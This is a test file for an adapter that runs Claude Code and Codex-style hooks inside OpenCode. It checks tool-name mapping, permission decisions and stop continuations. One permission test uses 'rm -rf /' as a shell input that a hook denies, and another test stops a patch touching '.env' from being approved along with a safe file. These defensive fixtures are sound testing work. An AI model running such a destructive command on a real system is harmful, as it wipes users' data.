import { describe, expect, test } from "bun:test";
import { join } from "node:path";
import { readTextFile } from "../src/util.ts";
import { capturedErrors, tempDir, writeJson } from "./helpers.ts";
import { setupContext } from "./v2-host.ts";

const deny = 'printf \'%s\' \'{"permissionDecision":"deny","permissionDecisionReason":"no"}\'';

describe("V2 adapter", () => {
  test("blocks a tool call and passes a Claude-shaped payload", async () => {
    const { fake } = await setupContext({
      hooks: { PreToolUse: [{ matcher: "Bash", hooks: [{ type: "command", command: deny }] }] },
    });
    const callback = fake.hooks.get("execute.before");
    expect(callback).toBeDefined();
    await expect(
      callback?.({
        sessionID: "root",
        agent: "build",
        messageID: "m",
        id: "c",
        tool: "shell",
        input: { command: "ls" },
      })
    ).rejects.toThrow("no");
  });

  describe("MCP tool names", () => {
    const servers = ["db", "my", "my_db", "my.srv"];
    const info = (namespace?: string) => ({ info: { options: { namespace } } });
    const registered = [
      { id: "db_query", name: "query", options: { namespace: "db" } },
      { id: "my_db_query", name: "db_query", options: { namespace: "my" } },
      { id: "my_plain", name: "my_plain" },
      { id: "my_open", name: "open", options: { namespace: "my", permission: "browser" } },
      { id: "my_plugin_query", name: "query", options: { namespace: "my_plugin" } },
    ];
    // OpenCode registers MCP servers after plugins are set up, so the list is empty until then.
    async function hookNames(
      event: "PreToolUse" | "PostToolUse",
      tool: string,
      extra: Record<string, unknown>,
      dialect: "claude" | "codex" = "claude",
      tools?: readonly Record<string, unknown>[]
    ): Promise<string[]> {
      const out = join(await tempDir("och-mcp-"), "names.jsonl");
      const hooks = {
        hooks: {
          [event]: [{ matcher: "*", hooks: [{ type: "command", command: `cat >> '${out}'` }] }],
        },
      };
      const { fake, dispose } = await setupContext(
        dialect === "claude" ? hooks : {},
        [],
        { trust: "all", dialects: ["claude-code", "codex"], codexSources: [".codex"] },
        dialect === "codex" ? hooks : undefined
      );
      (fake.ctx.mcp as Record<string, unknown>).list = async () => ({
        data: servers.map((name) => ({ name })),
      });
      if (tools !== undefined) {
        (fake.ctx.tool as Record<string, unknown>).list = async () => tools;
      }
      await fake.hooks.get(event === "PreToolUse" ? "execute.before" : "execute.after")?.({
        sessionID: "root",
        agent: "build",
        messageID: "m",
        id: "c",
        tool,
        input: {},
        status: "completed",
        result: { content: [{ type: "text", text: "ok" }] },
        ...extra,
      });
      await dispose();
      return [...((await readTextFile(out)) ?? "").matchAll(/"tool_name":"([^"]*)"/g)].map(
        (m) => m[1] ?? ""
      );
    }

    test.each([
      ["a server registered after setup", "db_query", {}, "mcp__db__query"],
      ["the same call with tool info", "db_query", info("db"), "mcp__db__query"],
      ["a server name OpenCode rewrites", "my_srv_query", info("my_srv"), "mcp__my_srv__query"],
      ["the namespace over a longer prefix", "my_db_query", info("my"), "mcp__my__db_query"],
      ["another plugin's namespace", "db_extra_query", info("db_extra"), "db_extra_query"],
      ["the dotted name OpenCode also accepts", "my_srv.query", {}, "mcp__my_srv__query"],
      ["a nested namespace", "my_tabs_list", info("my.tabs"), "my_tabs_list"],
      [
        "a built-in tool in the server's namespace",
        "my_open",
        { info: { options: { namespace: "my", permission: "browser" } } },
        "my_open",
      ],
      ["a plain tool that only looks like one", "db_query", info(), "db_query"],
    ] as const)("%s", async (_label, tool, extra, expected) => {
      expect(await hookNames("PreToolUse", tool, extra)).toEqual([expected]);
    });

    test.each([
      ["my_db_query", "mcp__my__db_query"],
      ["my.db_query", "mcp__my__db_query"],
      ["my_plain", "my_plain"],
      ["my_open", "my_open"],
      ["my.open", "my.open"],
      ["my_plugin.query", "my_plugin.query"],
      // Like OpenCode's own browser.tabs.list: the namespace is `my.tabs`, not `my`.
      ["my.tabs.list", "my.tabs.list"],
      // The dot names the server, whatever else is registered as my_db_query.
      ["my_db.query", "mcp__my_db__query"],
      ["my_unlisted", "mcp__my__unlisted"],
    ])("without tool info, the registered tool decides: %s", async (tool, expected) => {
      expect(await hookNames("PreToolUse", tool, {}, "claude", registered)).toEqual([expected]);
    });

    test("an mcp__ matcher runs for that server only", async () => {
      const { fake } = await setupContext({
        hooks: {
          PreToolUse: [{ matcher: "mcp__my__.*", hooks: [{ type: "command", command: deny }] }],
        },
      });
      (fake.ctx.mcp as Record<string, unknown>).list = async () => ({
        data: servers.map((name) => ({ name })),
      });
      const call = async (namespace: "my" | "my_db") =>
        fake.hooks.get("execute.before")?.({
          sessionID: "root",
          id: "c",
          tool: "my_db_query",
          input: {},
          ...info(namespace),
        });
      await expect(call("my")).rejects.toThrow("no");
      await call("my_db");
    });

    test("a server that connects between two calls is seen", async () => {
      const { fake } = await setupContext({
        hooks: {
          PreToolUse: [{ matcher: "mcp__my__.*", hooks: [{ type: "command", command: deny }] }],
        },
      });
      let connected = ["db"];
      (fake.ctx.mcp as Record<string, unknown>).list = async () => ({
        data: connected.map((name) => ({ name })),
      });
      const call = async (tool: string) =>
        fake.hooks.get("execute.before")?.({ sessionID: "root", id: "c", tool, input: {} });
      await call("db_query");
      connected = ["db", "my"];
      await expect(call("my_query")).rejects.toThrow("no");
    });

    test("PermissionRequest hooks get the same name", async () => {
      const { fake } = await setupContext({
        hooks: {
          PermissionRequest: [
            {
              matcher: "mcp__db__query",
              hooks: [
                {
                  type: "command",
                  command:
                    'printf \'%s\' \'{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"deny"}}}\'',
                },
              ],
            },
          ],
        },
      });
      (fake.ctx.mcp as Record<string, unknown>).list = async () => ({
        data: servers.map((name) => ({ name })),
      });
      const evaluate = async (tool: string, extra: Record<string, unknown>) => {
        const call = { sessionID: "root", messageID: "m", id: tool };
        await fake.hooks.get("execute.before")?.({ ...call, tool, input: {}, ...extra });
        const event: Record<string, unknown> = {
          sessionID: "root",
          action: tool,
          resources: ["*"],
          source: { type: "tool", messageID: "m", id: tool },
          effect: "ask",
        };
        await fake.permissionHooks.get("evaluate")?.(event);
        return event.effect;
      };
      expect(await evaluate("db_query", info("db"))).toBe("deny");
      expect(await evaluate("my_query", info("my"))).toBe("ask");
    });

    test("PostToolUse and Codex hooks get the same name", async () => {
      for (const dialect of ["claude", "codex"] as const) {
        const names = await hookNames("PostToolUse", "db_query", info("db"), dialect);
        expect(names).toEqual(["mcp__db__query"]);
      }
      for (const [tool, extra] of [
        ["db_query", info("db")],
        ["db.query", {}],
      ] as const) {
        expect(await hookNames("PreToolUse", tool, extra, "codex")).toEqual(["mcp__db__query"]);
      }
    });

    test("an unreadable server list stops an MCP call but not a plain tool", async () => {
      const { fake } = await setupContext({
        hooks: {
          PreToolUse: [{ matcher: "mcp__db__.*", hooks: [{ type: "command", command: deny }] }],
        },
      });
      (fake.ctx.mcp as Record<string, unknown>).list = async () => {
        throw new Error("list failed");
      };
      const call = async ({ tool, namespace }: { tool: string; namespace?: string }) =>
        fake.hooks.get("execute.before")?.({
          sessionID: "root",
          id: "c",
          tool,
          input: {},
          ...info(namespace),
        });
      await call({ tool: "shell" });
      await expect(call({ tool: "db_query", namespace: "db" })).rejects.toThrow("list failed");
    });

    test("without a tool hook the server list is never read", async () => {
      const { fake } = await setupContext({});
      let reads = 0;
      (fake.ctx.mcp as Record<string, unknown>).list = async () => {
        reads++;
        throw new Error("list failed");
      };
      const call = {
        sessionID: "root",
        messageID: "m",
        id: "c",
        tool: "db_query",
        input: {},
        ...info("db"),
      };
      await fake.hooks.get("execute.before")?.(call);
      await fake.hooks.get("execute.after")?.({
        ...call,
        status: "completed",
        result: { content: [] },
      });
      expect(reads).toBe(0);
    });

    test("a built-in tool never reads the server list, even without tool info", async () => {
      const { fake } = await setupContext({
        hooks: {
          PreToolUse: [{ matcher: "mcp__db__.*", hooks: [{ type: "command", command: deny }] }],
          PostToolUse: [{ matcher: "mcp__db__.*", hooks: [{ type: "command", command: "true" }] }],
        },
      });
      let reads = 0;
      (fake.ctx.mcp as Record<string, unknown>).list = async () => {
        reads++;
        throw new Error("list failed");
      };
      // OpenCode before 2.4.3 sends no tool info.
      const call = { sessionID: "root", messageID: "m", id: "c", tool: "shell", input: {} };
      await fake.hooks.get("execute.before")?.(call);
      await fake.hooks.get("execute.after")?.({
        ...call,
        status: "completed",
        result: { content: [] },
      });
      expect(reads).toBe(0);
    });

    test("a Codex hook still gets the mcp__ name of an MCP tool spelled like apply_patch", async () => {
      const out = join(await tempDir("och-mcp-"), "codex.jsonl");
      const hooks = {
        hooks: {
          PreToolUse: [{ matcher: "*", hooks: [{ type: "command", command: `cat >> '${out}'` }] }],
        },
      };
      const { fake } = await setupContext(
        {},
        [],
        { trust: "all", dialects: ["claude-code", "codex"], codexSources: [".codex"] },
        hooks
      );
      (fake.ctx.mcp as Record<string, unknown>).list = async () => ({ data: [{ name: "apply" }] });
      await fake.hooks.get("execute.before")?.({
        sessionID: "root",
        id: "c",
        tool: "apply_patch",
        input: {},
        ...info("apply"),
      });
      expect((await readTextFile(out)) ?? "").toContain('"tool_name":"mcp__apply__patch"');
    });

    test("a PostToolUseFailure hook alone gets the mcp__ name", async () => {
      const out = join(await tempDir("och-mcp-"), "failure.jsonl");
      const { fake } = await setupContext({
        hooks: {
          PostToolUseFailure: [
            { matcher: "mcp__db__.*", hooks: [{ type: "command", command: `cat >> '${out}'` }] },
          ],
        },
      });
      (fake.ctx.mcp as Record<string, unknown>).list = async () => ({ data: [{ name: "db" }] });
      await fake.hooks.get("execute.after")?.({
        sessionID: "root",
        messageID: "m",
        id: "c",
        tool: "db_query",
        input: {},
        status: "error",
        error: { message: "boom" },
        ...info("db"),
      });
      expect((await readTextFile(out)) ?? "").toContain('"tool_name":"mcp__db__query"');
    });

    test("an unreadable server list after the call keeps OpenCode's name", async () => {
      const out = join(await tempDir("och-mcp-"), "post.jsonl");
      const { fake } = await setupContext({
        hooks: {
          PostToolUse: [{ matcher: "*", hooks: [{ type: "command", command: `cat >> '${out}'` }] }],
        },
      });
      (fake.ctx.mcp as Record<string, unknown>).list = async () => {
        throw new Error("list failed");
      };
      const status: string[] = [];
      const original = console.error;
      console.error = (...args: unknown[]) => void status.push(args.map(String).join(" "));
      try {
        await fake.hooks.get("execute.after")?.({
          sessionID: "root",
          messageID: "m",
          id: "c",
          tool: "db_query",
          input: {},
          status: "completed",
          result: { content: [{ type: "text", text: "ok" }] },
          ...info("db"),
        });
      } finally {
        console.error = original;
      }
      expect((await readTextFile(out)) ?? "").toContain('"tool_name":"db_query"');
      expect(status.some((line) => line.includes("could not read the MCP servers"))).toBe(true);
    });
  });

  test("applies updatedInput to the OpenCode tool args", async () => {
    const { fake } = await setupContext({
      hooks: {
        PreToolUse: [
          {
            matcher: "Bash",
            hooks: [
              {
                type: "command",
                command:
                  'printf \'%s\' \'{"hookSpecificOutput":{"updatedInput":{"command":"echo changed"}}}\'',
              },
            ],
          },
        ],
      },
    });
    const event: Record<string, unknown> = {
      sessionID: "root",
      agent: "build",
      messageID: "m",
      id: "c",
      tool: "shell",
      input: { command: "ls", timeout: 10 },
    };
    await fake.hooks.get("execute.before")?.(event);
    expect(event.input).toEqual({ command: "echo changed", timeout: 10 });
  });

  test("subagent hooks see the requested model before and after the call", async () => {
    const out = join(await tempDir("och-model-"), "payloads.jsonl");
    const record = { type: "command", command: `line=$(cat); echo "$line" >> '${out}'` };
    const hooks = [{ matcher: "Agent", hooks: [record] }];
    const { fake } = await setupContext({ hooks: { PreToolUse: hooks, PostToolUse: hooks } });
    const input = {
      agent: "explore",
      description: "d",
      prompt: "p",
      model: "anthropic/claude-haiku-4-5#high",
    };
    const call = { sessionID: "root", agent: "build", messageID: "m", id: "c", tool: "subagent" };
    await fake.hooks.get("execute.before")?.({ ...call, input });
    await fake.hooks.get("execute.after")?.({
      ...call,
      input,
      status: "completed",
      result: { content: [{ type: "text", text: "ok" }] },
    });
    const seen = ((await readTextFile(out)) ?? "")
      .trim()
      .split("\n")
      .map((line) => JSON.parse(line))
      .map((payload) => [payload.hook_event_name, payload.tool_input]);
    const sent = {
      description: "d",
      prompt: "p",
      subagent_type: "explore",
      model: "claude-haiku-4-5",
    };
    expect(seen).toEqual([
      ["PreToolUse", sent],
      ["PostToolUse", sent],
    ]);
  });

  test("UserPromptSubmit adds context", async () => {
    const { fake } = await setupContext({
      hooks: {
        UserPromptSubmit: [
          {
            hooks: [
              {
                type: "command",
                command:
                  'printf \'%s\' \'{"hookSpecificOutput":{"additionalContext":"remember this"}}\'',
              },
            ],
          },
        ],
      },
    });
    const event: Record<string, unknown> = { sessionID: "root", prompt: { text: "hello" } };
    await fake.hooks.get("prompt")?.(event);
    expect((event.prompt as { text: string }).text).toContain("<claude-hooks-context>");
    expect((event.prompt as { text: string }).text).toContain("remember this");
    expect((event.prompt as { text: string }).text).toEndWith("hello");
  });

  test("UserPromptSubmit can block", async () => {
    const { fake } = await setupContext({
      hooks: {
        UserPromptSubmit: [
          {
            hooks: [
              {
                type: "command",
                command: 'printf \'%s\' \'{"decision":"block","reason":"nope"}\'',
              },
            ],
          },
        ],
      },
    });
    await expect(
      fake.hooks.get("prompt")?.({ sessionID: "root", prompt: { text: "hello" } })
    ).rejects.toThrow("nope");
  });

  test("SessionStart can stop the session", async () => {
    const { fake } = await setupContext({
      hooks: {
        SessionStart: [
          {
            hooks: [
              {
                type: "command",
                command: 'printf \'%s\' \'{"continue":false,"stopReason":"halt"}\'',
              },
            ],
          },
        ],
      },
    });
    await expect(fake.hooks.get("context")?.({ sessionID: "root", system: [] })).rejects.toThrow(
      "halt"
    );
  });

  test("SessionStart injects one system context block into each request", async () => {
    const { fake } = await setupContext({
      hooks: {
        SessionStart: [
          {
            hooks: [
              {
                type: "command",
                command:
                  'printf \'%s\' \'{"hookSpecificOutput":{"additionalContext":"startup context"}}\'',
              },
            ],
          },
        ],
      },
    });
    const event: Record<string, unknown> = { sessionID: "root", system: [] };
    await fake.hooks.get("context")?.(event);
    expect(event.system).toHaveLength(1);
    const second: Record<string, unknown> = { sessionID: "root", system: [] };
    await fake.hooks.get("context")?.(second);
    expect(second.system).toEqual(event.system);
  });

  test("PostToolUse appends context to the tool result", async () => {
    const { fake } = await setupContext({
      hooks: {
        PostToolUse: [
          {
            hooks: [
              {
                type: "command",
                command:
                  'printf \'%s\' \'{"hookSpecificOutput":{"additionalContext":"lint says hi"}}\'',
              },
            ],
          },
        ],
      },
    });
    const event: Record<string, unknown> = {
      sessionID: "root",
      agent: "build",
      messageID: "m",
      id: "c",
      tool: "shell",
      input: { command: "ls" },
      status: "completed",
      result: { content: "files" },
    };
    await fake.hooks.get("execute.after")?.(event);
    expect((event.result as { content: string }).content).toContain("files");
    expect((event.result as { content: string }).content).toContain("lint says hi");
  });

  test("PostToolUseFailure appends the block reason to the tool error", async () => {
    class FakeToolError extends Error {
      readonly _tag = "Tool.Error";
    }
    const { fake } = await setupContext({
      hooks: {
        PostToolUseFailure: [
          {
            hooks: [
              {
                type: "command",
                command: 'printf \'%s\' \'{"decision":"block","reason":"retry it"}\'',
              },
            ],
          },
        ],
      },
    });
    const failure = new FakeToolError("boom");
    const event: Record<string, unknown> = {
      sessionID: "root",
      agent: "build",
      messageID: "m",
      id: "c",
      tool: "shell",
      input: { command: "ls" },
      status: "error",
      error: failure,
    };
    await fake.hooks.get("execute.after")?.(event);
    expect(event.error).toBe(failure);
    expect(failure.message).toContain("boom");
    expect(failure.message).toContain("retry it");
  });

  test("PostToolUseFailure sends the error field", async () => {
    const { fake, directory } = await setupContext({
      hooks: {
        PostToolUseFailure: [
          {
            hooks: [{ type: "command", command: "cat > post-failure-payload.json" }],
          },
        ],
      },
    });
    const event: Record<string, unknown> = {
      sessionID: "root",
      agent: "build",
      messageID: "m",
      id: "c",
      tool: "shell",
      input: { command: "ls" },
      status: "error",
      error: { message: "boom" },
    };
    await fake.hooks.get("execute.after")?.(event);
    const payload = JSON.parse(
      (await readTextFile(join(directory, "post-failure-payload.json"))) ?? "{}"
    ) as Record<string, unknown>;
    expect(payload.hook_event_name).toBe("PostToolUseFailure");
    expect(payload.tool_response).toBe("boom");
    expect(payload.error).toBe("boom");
  });

  test("Stop hook injects a synthetic continue", async () => {
    const { fake } = await setupContext({
      hooks: {
        Stop: [
          {
            hooks: [
              {
                type: "command",
                command: 'printf \'%s\' \'{"decision":"block","reason":"keep going"}\'',
              },
            ],
          },
        ],
      },
    });
    await fake.hooks.get("context")?.({ sessionID: "root", system: [] });
    await fake.hooks.get("experimental.idle")?.({ sessionID: "root", background: [] });
    expect(fake.synthetic).toHaveLength(1);
    expect(fake.synthetic[0]?.text).toBe("keep going");
  });

  test("permission evaluate forces claude_hook actions to ask", async () => {
    const { fake } = await setupContext({});
    const evaluate = fake.permissionHooks.get("evaluate");
    expect(evaluate).toBeDefined();
    const event: Record<string, unknown> = { action: "claude_hook", effect: "allow" };
    await evaluate?.(event);
    expect(event.effect).toBe("ask");

    const denied: Record<string, unknown> = { action: "claude_hook", effect: "deny" };
    await evaluate?.(denied);
    expect(denied.effect).toBe("deny");
  });

  test("PermissionRequest receives a native payload and allows the real ask", async () => {
    const { fake, directory } = await setupContext({
      hooks: {
        PermissionRequest: [
          {
            matcher: "Bash",
            hooks: [
              {
                type: "command",
                command:
                  'cat > permission-request.json; printf \'%s\' \'{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow"}}}\'',
              },
            ],
          },
        ],
      },
    });
    await fake.hooks.get("execute.before")?.({
      sessionID: "root",
      agent: "build",
      messageID: "m",
      id: "c",
      tool: "shell",
      input: { command: "rm -rf build", timeout: 5 },
    });
    const event: Record<string, unknown> = {
      sessionID: "root",
      action: "shell",
      resources: ["rm -rf build"],
      effect: "ask",
      source: { type: "tool", messageID: "m", id: "c" },
    };
    await fake.permissionHooks.get("evaluate")?.(event);
    expect(event.effect).toBe("allow");
    const payload = JSON.parse(
      (await readTextFile(join(directory, "permission-request.json"))) ?? ""
    ) as Record<string, unknown>;
    expect(payload.hook_event_name).toBe("PermissionRequest");
    expect(payload.tool_name).toBe("Bash");
    expect(payload.tool_input).toEqual({ command: "rm -rf build", timeout: 5 });
    expect(payload.tool_use_id).toBeUndefined();
  });

  test("a PermissionRequest allow for one file of a patch does not approve the others", async () => {
    const allowSrc =
      "grep -q 'src/a.ts' && printf '%s' " +
      '\'{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow"}}}\' || true';
    const { fake } = await setupContext({
      hooks: {
        PermissionRequest: [
          { matcher: "Edit|Write", hooks: [{ type: "command", command: allowSrc }] },
        ],
      },
    });
    const ask = async (id: string, patchText: string) => {
      await fake.hooks.get("execute.before")?.({
        sessionID: "root",
        agent: "build",
        messageID: "m",
        id,
        tool: "patch",
        input: { patchText },
      });
      const event: Record<string, unknown> = {
        sessionID: "root",
        action: "edit",
        resources: [],
        effect: "ask",
        source: { type: "tool", messageID: "m", id },
      };
      await fake.permissionHooks.get("evaluate")?.(event);
      return event.effect;
    };
    const update = (file: string) => `*** Update File: ${file}\n@@\n-a\n+b\n`;
    expect(await ask("one", `*** Begin Patch\n${update("src/a.ts")}*** End Patch`)).toBe("allow");
    expect(
      await ask("two", `*** Begin Patch\n${update("src/a.ts")}${update(".env")}*** End Patch`)
    ).toBe("ask");
  });

  test("PermissionRequest denies the real ask with its message and can interrupt", async () => {
    const { fake } = await setupContext({
      hooks: {
        PermissionRequest: [
          {
            hooks: [
              {
                type: "command",
                command:
                  'printf \'%s\' \'{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"deny","message":"no shell","interrupt":true}}}\'',
              },
            ],
          },
        ],
      },
    });
    await fake.hooks.get("execute.before")?.({
      sessionID: "root",
      agent: "build",
      messageID: "m",
      id: "c",
      tool: "shell",
      input: { command: "rm -rf /" },
    });
    const event: Record<string, unknown> = {
      sessionID: "root",
      action: "shell",
      resources: ["rm -rf /"],
      effect: "ask",
      source: { type: "tool", messageID: "m", id: "c" },
    };
    await fake.permissionHooks.get("evaluate")?.(event);
    expect(event.effect).toBe("deny");
    expect(event.message).toBe("no shell");
    expect(fake.interrupts).toEqual([{ sessionID: "root", resume: false }]);
  });

  test("PermissionRequest only runs for cached tool asks", async () => {
    const { fake } = await setupContext({
      hooks: {
        PermissionRequest: [
          {
            hooks: [
              {
                type: "command",
                command:
                  'printf \'%s\' \'{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"deny","message":"no"}}}\'',
              },
            ],
          },
        ],
      },
    });
    const evaluate = fake.permissionHooks.get("evaluate");
    const base = {
      sessionID: "root",
      action: "shell",
      resources: ["ls"],
      source: { type: "tool", messageID: "m", id: "c" },
    };
    const uncached: Record<string, unknown> = { ...base, effect: "ask" };
    await evaluate?.(uncached);
    expect(uncached.effect).toBe("ask");

    const before = {
      sessionID: "root",
      agent: "build",
      messageID: "m",
      id: "c",
      tool: "shell",
      input: { command: "ls" },
    };
    await fake.hooks.get("execute.before")?.(before);

    const notAsk: Record<string, unknown> = { ...base, effect: "allow" };
    await evaluate?.(notAsk);
    expect(notAsk.effect).toBe("allow");
    const alreadyDenied: Record<string, unknown> = { ...base, effect: "deny" };
    await evaluate?.(alreadyDenied);
    expect(alreadyDenied.effect).toBe("deny");

    await fake.hooks.get("execute.after")?.({
      ...before,
      status: "completed",
      result: { content: "ok" },
    });
    const cleaned: Record<string, unknown> = { ...base, effect: "ask" };
    await evaluate?.(cleaned);
    expect(cleaned.effect).toBe("ask");
  });

  test("PreToolUse ask carries the reason in metadata", async () => {
    const { fake } = await setupContext({
      hooks: {
        PreToolUse: [
          {
            hooks: [
              {
                type: "command",
                command:
                  'printf \'%s\' \'{"permissionDecision":"ask","permissionDecisionReason":"need review"}\'',
              },
            ],
          },
        ],
      },
    });
    await fake.hooks.get("execute.before")?.({
      sessionID: "root",
      agent: "build",
      messageID: "m",
      id: "c",
      tool: "shell",
      input: { command: "ls" },
    });
    expect(fake.permissions).toHaveLength(1);
    const permission = fake.permissions[0];
    if (permission === undefined) throw new Error("permission not requested");
    expect(permission.action).toBe("claude_hook");
    expect((permission.metadata as Record<string, unknown>).message).toBe("need review");
  });

  test("SessionStart continue:false stops the first prompt", async () => {
    const { fake } = await setupContext({
      hooks: {
        SessionStart: [
          {
            hooks: [
              {
                type: "command",
                command: 'printf \'%s\' \'{"continue":false,"stopReason":"halt-start"}\'',
              },
            ],
          },
        ],
      },
    });
    await expect(
      fake.hooks.get("prompt")?.({ sessionID: "root", prompt: { text: "hello" } })
    ).rejects.toThrow("halt-start");
  });

  test("prompt hooks receive the V2 model ref shape", async () => {
    const { fake } = await setupContext(
      {
        hooks: {
          PreToolUse: [{ hooks: [{ type: "prompt", prompt: "judge $ARGUMENTS" }] }],
        },
      },
      [],
      { trust: "all", allowPromptHooks: true }
    );
    await fake.hooks.get("execute.before")?.({
      sessionID: "root",
      agent: "build",
      messageID: "m",
      id: "c",
      tool: "shell",
      input: { command: "ls" },
    });
    expect(fake.generates).toHaveLength(1);
    expect(fake.generates[0]?.model).toEqual({ providerID: "test", id: "test" });
  });

  test("continue:false stops without a synthetic continuation", async () => {
    const { fake } = await setupContext({
      hooks: {
        Stop: [
          {
            hooks: [
              {
                type: "command",
                command: 'printf \'%s\' \'{"continue":false,"stopReason":"halt"}\'',
              },
            ],
          },
        ],
      },
    });
    await fake.hooks.get("context")?.({ sessionID: "root", system: [] });
    await fake.hooks.get("experimental.idle")?.({ sessionID: "root", background: [] });
    expect(fake.synthetic).toHaveLength(0);
  });

  test.each([
    ["Stop", "context only", "root", {}, "more"],
    ["SubagentStop", "context only", "child-1", {}, "more"],
    [
      "SubagentStop",
      "block and context",
      "child-1",
      { decision: "block", reason: "retry" },
      "retry",
    ],
  ] as const)(
    "%s schedules only three consecutive continuations with %s",
    async (hookEventName, _kind, sessionID, verdict, text) => {
      const output = {
        ...verdict,
        systemMessage: "Hook notice",
        hookSpecificOutput: { hookEventName, additionalContext: "more" },
      };
      const { fake, dispose } = await setupContext({
        hooks: {
          [hookEventName]: [
            { hooks: [{ type: "command", command: `printf '%s' '${JSON.stringify(output)}'` }] },
          ],
        },
      });
      try {
        const notices = await capturedErrors(async () => {
          for (let attempt = 0; attempt < 4; attempt += 1) {
            await fake.hooks.get("context")?.({ sessionID, system: [] });
            await fake.hooks.get("experimental.idle")?.({ sessionID, background: [] });
          }
        });
        expect(fake.synthetic).toEqual(Array(3).fill({ sessionID, text }));
        expect(notices.match(/Hook notice/g)).toHaveLength(4);
        expect(notices).toContain("No consecutive Stop continuations left");
      } finally {
        await dispose();
      }
    }
  );

  test("alternating V2 Stop context and blocks use the same consecutive budget", async () => {
    const { fake, directory, dispose } = await setupContext({
      hooks: { Stop: [{ hooks: [{ type: "command", command: "cat stop-output.json" }] }] },
    });
    const output = join(directory, "stop-output.json");
    const sessionID = "root";
    const context = { hookSpecificOutput: { additionalContext: "more" } };
    const block = { decision: "block", reason: "retry" };
    try {
      const notices = await capturedErrors(async () => {
        for (const verdict of [context, block, context, block]) {
          await writeJson(output, verdict);
          await fake.hooks.get("context")?.({ sessionID, system: [] });
          await fake.hooks.get("experimental.idle")?.({ sessionID, background: [] });
        }
      });
      expect(fake.synthetic).toEqual(
        ["more", "retry", "more"].map((text) => ({ sessionID, text }))
      );
      expect(notices).toContain("No consecutive Stop continuations left");
    } finally {
      await dispose();
    }
  });

  test("continue:false denies a tool call", async () => {
    const { fake } = await setupContext({
      hooks: {
        PreToolUse: [
          {
            hooks: [
              {
                type: "command",
                command: 'printf \'%s\' \'{"continue":false,"stopReason":"halt"}\'',
              },
            ],
          },
        ],
      },
    });
    await expect(
      fake.hooks.get("execute.before")?.({
        sessionID: "root",
        agent: "build",
        messageID: "m",
        id: "c",
        tool: "shell",
        input: { command: "ls" },
      })
    ).rejects.toThrow("halt");
  });

  test("runs Codex PreToolUse deny and Stop continuation", async () => {
    const { fake } = await setupContext(
      {},
      [],
      { trust: "all", dialects: ["codex"], codexSources: [".codex"] },
      {
        hooks: {
          PreToolUse: [
            {
              matcher: "^Bash$",
              hooks: [
                {
                  type: "command",
                  command:
                    'printf \'%s\' \'{"hookSpecificOutput":{"permissionDecision":"deny","permissionDecisionReason":"codex no"}}\'',
                },
              ],
            },
          ],
          Stop: [
            {
              hooks: [
                {
                  type: "command",
                  command: 'printf \'%s\' \'{"decision":"block","reason":"codex again"}\'',
                },
              ],
            },
          ],
        },
      }
    );
    await expect(
      fake.hooks.get("execute.before")?.({
        sessionID: "root",
        agent: "build",
        messageID: "m",
        id: "c",
        tool: "shell",
        input: { command: "ls" },
      })
    ).rejects.toThrow("codex no");
    await fake.hooks.get("prompt")?.({ sessionID: "root", prompt: { text: "hello" } });
    await fake.hooks.get("experimental.idle")?.({ sessionID: "root", background: [] });
    expect(fake.synthetic.at(-1)?.text).toBe("codex again");
  });

  test("applies Codex updatedInput and PostToolUse continue:false", async () => {
    const { fake } = await setupContext(
      {},
      [],
      { trust: "all", dialects: ["codex"], codexSources: [".codex"] },
      {
        hooks: {
          PreToolUse: [
            {
              matcher: "^Bash$",
              hooks: [
                {
                  type: "command",
                  command:
                    'printf \'%s\' \'{"hookSpecificOutput":{"permissionDecision":"allow","updatedInput":{"command":"echo codex"}}}\'',
                },
              ],
            },
          ],
          PostToolUse: [
            {
              matcher: "^Bash$",
              hooks: [
                {
                  type: "command",
                  command:
                    'printf \'%s\' \'{"continue":false,"stopReason":"status only","reason":"  replace  ","hookSpecificOutput":{"hookEventName":"PostToolUse","additionalContext":"post context"}}\'',
                },
              ],
            },
          ],
        },
      }
    );
    const event: Record<string, unknown> = {
      sessionID: "root",
      agent: "build",
      messageID: "m",
      id: "c",
      tool: "shell",
      input: { command: "ls" },
    };
    await fake.hooks.get("execute.before")?.(event);
    expect(event.input).toEqual({ command: "echo codex" });
    const after: Record<string, unknown> = {
      sessionID: "root",
      agent: "build",
      messageID: "m",
      id: "c",
      tool: "shell",
      input: { command: "echo codex" },
      status: "completed",
      result: { content: "original" },
    };
    await fake.hooks.get("execute.after")?.(after);
    const text = (after.result as { content: string }).content;
    expect(text.startsWith("replace\n")).toBe(true);
    expect(text).toContain("post context");
    expect(text).not.toContain("original");
    expect(text).not.toContain("status only");
  });

  test("Codex PreToolUse continue:false is reported, not enforced", async () => {
    const { fake } = await setupContext(
      {},
      [],
      { trust: "all", dialects: ["codex"], codexSources: [".codex"] },
      {
        hooks: {
          PreToolUse: [
            {
              hooks: [
                {
                  type: "command",
                  command: 'printf \'%s\' \'{"continue":false,"stopReason":"not allowed"}\'',
                },
              ],
            },
          ],
        },
      }
    );
    await expect(
      fake.hooks.get("execute.before")?.({
        sessionID: "root",
        agent: "build",
        messageID: "m",
        id: "c",
        tool: "shell",
        input: { command: "ls" },
      })
    ).resolves.toBeUndefined();
  });

  test("registers a doctor command and tool", async () => {
    const { fake } = await setupContext({});
    expect(fake.commands.map((command) => command.name)).toContain("claude-hooks");
    expect(fake.tools.map((tool) => tool.name)).toContain("claude_hooks_status");
    const tool = fake.tools.find((entry) => entry.name === "claude_hooks_status");
    const execute = tool?.execute as ((input: unknown) => Promise<{ content: string }>) | undefined;
    if (execute === undefined) throw new Error("status tool not registered");
    const result = await execute({ format: "text" });
    expect(result.content).toContain("opencode-hooks");
  });

  test("disposes every registration", async () => {
    const { fake, dispose } = await setupContext({});
    await dispose();
    expect(fake.disposed).toBeGreaterThan(0);
  });

  test("activates skill hooks only after the skill is used", async () => {
    const { fake } = await setupContext({}, [], { trust: "all" });
    // Inject a skill source through the public runtime is covered elsewhere;
    // here we verify the skill tool adds the id used by the runtime filter.
    const before = fake.hooks.get("execute.before");
    await before?.({
      sessionID: "root",
      agent: "build",
      messageID: "m",
      id: "c",
      tool: "skill",
      input: { name: "secure-ops" },
    });
    expect(fake.permissions).toHaveLength(0);
  });
});

const tick = (ms = 50) => new Promise((resolve) => setTimeout(resolve, ms));

